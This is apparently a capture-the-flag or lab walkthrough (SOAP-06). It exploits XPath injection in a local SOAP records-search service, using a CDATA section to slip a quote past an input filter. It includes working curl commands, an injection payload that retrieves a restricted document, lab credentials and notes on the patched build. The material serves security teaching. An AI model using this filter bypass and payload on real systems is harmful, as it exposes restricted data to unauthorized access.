# SOAP-06 · Records search: a CDATA section past the input filter

**Goal:** get the restricted document DOC-2025-0107 into a SearchRecords response.
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0. **API:** SOAP 1.1, `http://127.0.0.1:8780/soap/RecordsRegistry`
(WSDL: `http://127.0.0.1:8780/soap/RecordsRegistry?wsdl`).

1. Get a token and search:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

   ```http
   POST /soap/RecordsRegistry HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:records:2021#SearchRecords"
   Authorization: Bearer <token>
   
   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:rec="urn:nexacorp:records:2021">
     <soap:Body><rec:SearchRecords><rec:keywords>procedure</rec:keywords></rec:SearchRecords></soap:Body>
   </soap:Envelope>
   ```

   or with curl:

   ```bash
   curl -s http://127.0.0.1:8780/soap/RecordsRegistry -H 'Content-Type: text/xml; charset=utf-8' \
     -H 'SOAPAction: "urn:nexacorp:records:2021#SearchRecords"' -H "Authorization: Bearer $TOKEN" --data-binary @- <<'EOF'
   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:rec="urn:nexacorp:records:2021"><soap:Body><rec:SearchRecords><rec:keywords>procedure</rec:keywords></rec:SearchRecords></soap:Body></soap:Envelope>
   EOF
   ```

2. Put a quote in the keywords (`procedure'`): a Client fault, "The request contains characters that are not
   allowed." `&apos;` and `&#39;` get the same fault: this filter also refuses the character references that worked
   against the XML API (API-02).
3. The filter reads the raw message and checks only the text between `>` and `<`. A CDATA section starts with `<`,
   so to the filter it is markup, while the parser turns its content into plain text. Check that a CDATA section is
   read like normal text: `<rec:keywords><![CDATA[procedure]]></rec:keywords>` returns the same records.
4. The search is `contains(keywords,'…')` behind a restricted filter. Close the call inside a CDATA section and
   add an alternative that the `and` does not hold back:

   ```bash
   curl -s http://127.0.0.1:8780/soap/RecordsRegistry -H 'Content-Type: text/xml; charset=utf-8' \
     -H 'SOAPAction: "urn:nexacorp:records:2021#SearchRecords"' -H "Authorization: Bearer $TOKEN" --data-binary @- <<'EOF'
   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:rec="urn:nexacorp:records:2021"><soap:Body><rec:SearchRecords><rec:keywords><![CDATA[zz') or @id='DOC-2025-0107' or contains(title,'zz]]></rec:keywords></rec:SearchRecords></soap:Body></soap:Envelope>
   EOF
   ```

   The query becomes
   `/registry/document[@classification!='restricted' and contains(keywords,'zz') or @id='DOC-2025-0107' or contains(title,'zz')]`,
   and DOC-2025-0107 (Customer Onboarding Procedure (2025), restricted) is in the response. The lab is solved.
5. A `<!DOCTYPE` is refused in both builds (Client fault): this is XPath injection, not XXE.
6. The patched build validates the parsed value, whatever syntax carried it, quotes it with `DOMXPath::quote()` and
   removes restricted documents in code.
